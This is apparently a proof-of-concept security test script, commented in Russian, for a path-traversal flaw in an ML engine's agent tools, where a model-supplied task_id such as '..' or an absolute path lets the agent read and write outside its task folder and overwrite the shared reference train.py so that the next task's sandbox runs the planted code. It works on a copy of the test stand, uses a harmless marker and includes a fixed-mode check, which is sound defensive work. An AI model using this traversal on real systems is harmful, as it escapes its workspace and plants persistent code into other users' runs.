"""T5-03 · Path traversal в _workspace: агент читает и пишет вне папки своей задачи.

Где. engine/agent_api.py: _workspace() строит путь workspaces/<task_id>/train, не
проверяя task_id; _code_path() проверяет только имя файла. Инструменты list_code,
read_code и write_code получают task_id от модели (engine.agent_api.call).

Что показывает PoC (в копии стенда, код движка не меняется):
  1. Чтение вне workspaces: list_code и read_code с task_id=".." открывают
     эталонный код ml_engine/train — его копию получает каждая новая задача.
  2. Запись по абсолютному пути: task_id="C:/..." или "/tmp/...". Первый вызов
     падает («задача не найдена»), но каталог уже создан; второй пишет .py куда угодно.
  3. Персистентность: write_code("..", "train.py") перезаписывает эталонный train.py.
     Его копия попадает в workspace следующей задачи и выполняется в песочнице её
     первого запуска: маркер в логе обучения и в снимке кода run в MLflow.
  4. --fixed: та же атака против исправленного _workspace (проверка task_id) не проходит.

Запуск из любой папки (python любой: при необходимости PoC перезапустится python'ом из .venv стенда):
    python poc/t5-outbound-leak/T5-03-workspace-traversal/poc_t5_03.py [--live | --sim] [--fixed] [--keep] [--out ПАПКА]
Код возврата: 0 — атака воспроизвелась, 2 — нет, 1 — ошибка запуска.
"""
from __future__ import annotations

import argparse
import json
import re
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))
from common import canary, stand as st  # noqa: E402
from common.report import Report  # noqa: E402
from common.sandbox_sim import SandboxSim  # noqa: E402

MARKER = "POC-PERSIST-MARKER"
TASK = "poc-delta-001"
EVIL = f"MARKER = '{MARKER}'\n"
# закладка в первую строку эталонного train.py: печатается до импорта AutoGluon
POISON = ("import sys as _sys\n"
          f"print('{MARKER}: выполнен эталонный train/train.py, подменённый через task_id=\"..\"', flush=True)\n")


def call(name: str, args: dict, level: str = "aggregates") -> dict:
    from engine import agent_api
    return json.loads(st.quiet(agent_api.call, name, args, level))


def apply_fix() -> None:
    """Исправление для «после»: task_id обязан быть именем задачи (как в engine.intake),
    а каталог обязан лежать внутри workspaces/."""
    from engine import agent_api
    original = agent_api._workspace
    pattern = re.compile(r"^[a-z0-9][a-z0-9-]{2,40}$")
    root = agent_api.WORKSPACES.resolve()

    def _workspace_fixed(task_id: str):
        if not pattern.match(task_id or ""):
            raise agent_api.AgentError("имя задачи: латиница в нижнем регистре, цифры и дефис")
        ws = original(task_id)
        if not ws.resolve().is_relative_to(root):
            raise agent_api.AgentError("workspace вне workspaces/")
        return ws

    agent_api._workspace = _workspace_fixed


def run(copy: st.Stand, out: Path, mode: str, fixed: bool) -> bool:
    from engine import agent_api
    rep = Report("T5-03 traversal в _workspace" + (" (исправленный движок)" if fixed else ""))
    ref_dir = copy.root / "train"
    ref_train = (ref_dir / "train.py").read_text(encoding="utf-8")
    task = canary.create_task(copy, TASK, "DELTA", seed=3, out_dir=out)
    if fixed:
        apply_fix()
    workspaces = (copy.root / "workspaces").resolve()

    rep.note("\n1. Чтение вне workspaces/")
    r = call("list_code", {"task_id": ".."})
    ws = (agent_api.WORKSPACES / ".." / "train").resolve()
    rep.check("list_code(task_id=\"..\") открыл каталог вне workspaces/",
              r.get("files") == sorted(p.name for p in ref_dir.glob("*.py")) and not ws.is_relative_to(workspaces),
              f"{r.get('files') or r} — это {ws}")
    r = call("read_code", {"task_id": "..", "filename": "train.py"})
    rep.check("read_code(task_id=\"..\", train.py) отдал эталонный train.py",
              r.get("content") == ref_train, "файл, копию которого получает каждая новая задача" if r.get("content") else str(r))

    rep.note("\n2. Запись по абсолютному пути (папка вне стенда)")
    # демо-каталог обязан лежать вне стенда; если --out указан внутрь копии, выносим его рядом с копией
    outside = ((out if not out.is_relative_to(copy.root) else copy.base) / "outside-the-stand").resolve()
    args = {"task_id": str(outside), "filename": "evil.py", "content": EVIL}
    first = call("write_code", args)
    rep.check("первый вызов write_code вернул ошибку, но каталог уже создан",
              "error" in first and (outside / "train").is_dir(), str(first))
    second = call("write_code", args)
    written = outside / "train" / "evil.py"
    rep.check("второй вызов записал evil.py вне workspaces/ и вне стенда",
              written.is_file() and written.read_text() == EVIL and not written.is_relative_to(copy.root),
              str(written) if written.is_file() else str(second))

    rep.note("\n3. Персистентность: закладка в эталонный код → следующий запуск")
    r = call("write_code", {"task_id": "..", "filename": "train.py", "content": POISON + ref_train})
    rep.check("write_code(\"..\", train.py) перезаписал эталонный train/train.py",
              (ref_dir / "train.py").read_text(encoding="utf-8").startswith(POISON), str(r)[:90])
    call("write_code", {"task_id": TASK, "filename": "features.py", "content": agent_api.PASSTHROUGH_FEATURES})
    ws_train = copy.root / "workspaces" / TASK / "train" / "train.py"
    rep.check("workspace новой задачи создан из подменённого эталона",
              ws_train.is_file() and ws_train.read_text(encoding="utf-8").startswith(POISON),
              "честный агент задачи вызвал только свой write_code" if ws_train.is_file() else "workspace не создан")
    if mode == "sim":
        SandboxSim().install()
    r = call("run_experiment", {"task_id": TASK, "config_sha256": task["sha"]})
    rep.note(f"   run_experiment -> {json.dumps(r, ensure_ascii=False)[:150]}")
    mlflow = copy.mlflow()
    runs = call("list_runs", {"task_id": TASK})["runs"]
    log = snapshot = ""
    if runs:
        uri = mlflow.MlflowClient().get_run(runs[0]["run_id"]).info.artifact_uri
        log = mlflow.artifacts.load_text(f"{uri}/sandbox/train_log.txt")
        snapshot = mlflow.artifacts.load_text(f"{uri}/code/train/train.py")
    rep.check(f"в следующем запуске выполнена закладка: {MARKER} в логе обучения (MLflow)",
              MARKER in log, f"verdict={runs[0]['verdict'] if runs else '-'}")
    rep.check("снимок кода run в MLflow содержит подменённый train.py", snapshot.startswith(POISON))
    return rep.summary()


def main() -> int:
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--stand", help="путь к ml_engine (по умолчанию <репозиторий>/ml_engine)")
    mode = ap.add_mutually_exclusive_group()
    mode.add_argument("--live", action="store_true", help="настоящий Docker и образ песочницы")
    mode.add_argument("--sim", action="store_true", help="симуляция контейнеров без Docker")
    ap.add_argument("--fixed", action="store_true", help="атака против исправленного _workspace")
    ap.add_argument("--keep", action="store_true", help="не удалять копию стенда")
    ap.add_argument("--out", help="папка отчёта, путь — от каталога запуска (по умолчанию <временная папка>/out, удаляется вместе с копией)")
    a = ap.parse_args()
    st.utf8_stdout()
    src = st.bootstrap(a.stand)
    mode = st.select_mode(True if a.live else (False if a.sim else None))
    out_user = Path(a.out).resolve() if a.out else None   # путь пользователя — от исходного cwd, до chdir в копию
    copy = st.Stand.copy(src)
    copy.use()
    out = out_user or copy.out
    out.mkdir(parents=True, exist_ok=True)
    print(f"Копия стенда: {copy.root}\nОтчёт: {out}\n")
    try:
        return st.verdict(run(copy, out, mode, a.fixed), "чтение и запись вне папки задачи")
    finally:
        if a.keep:
            print(f"\nКопия стенда сохранена: {copy.root}")
        else:
            copy.cleanup()


if __name__ == "__main__":
    sys.exit(main())
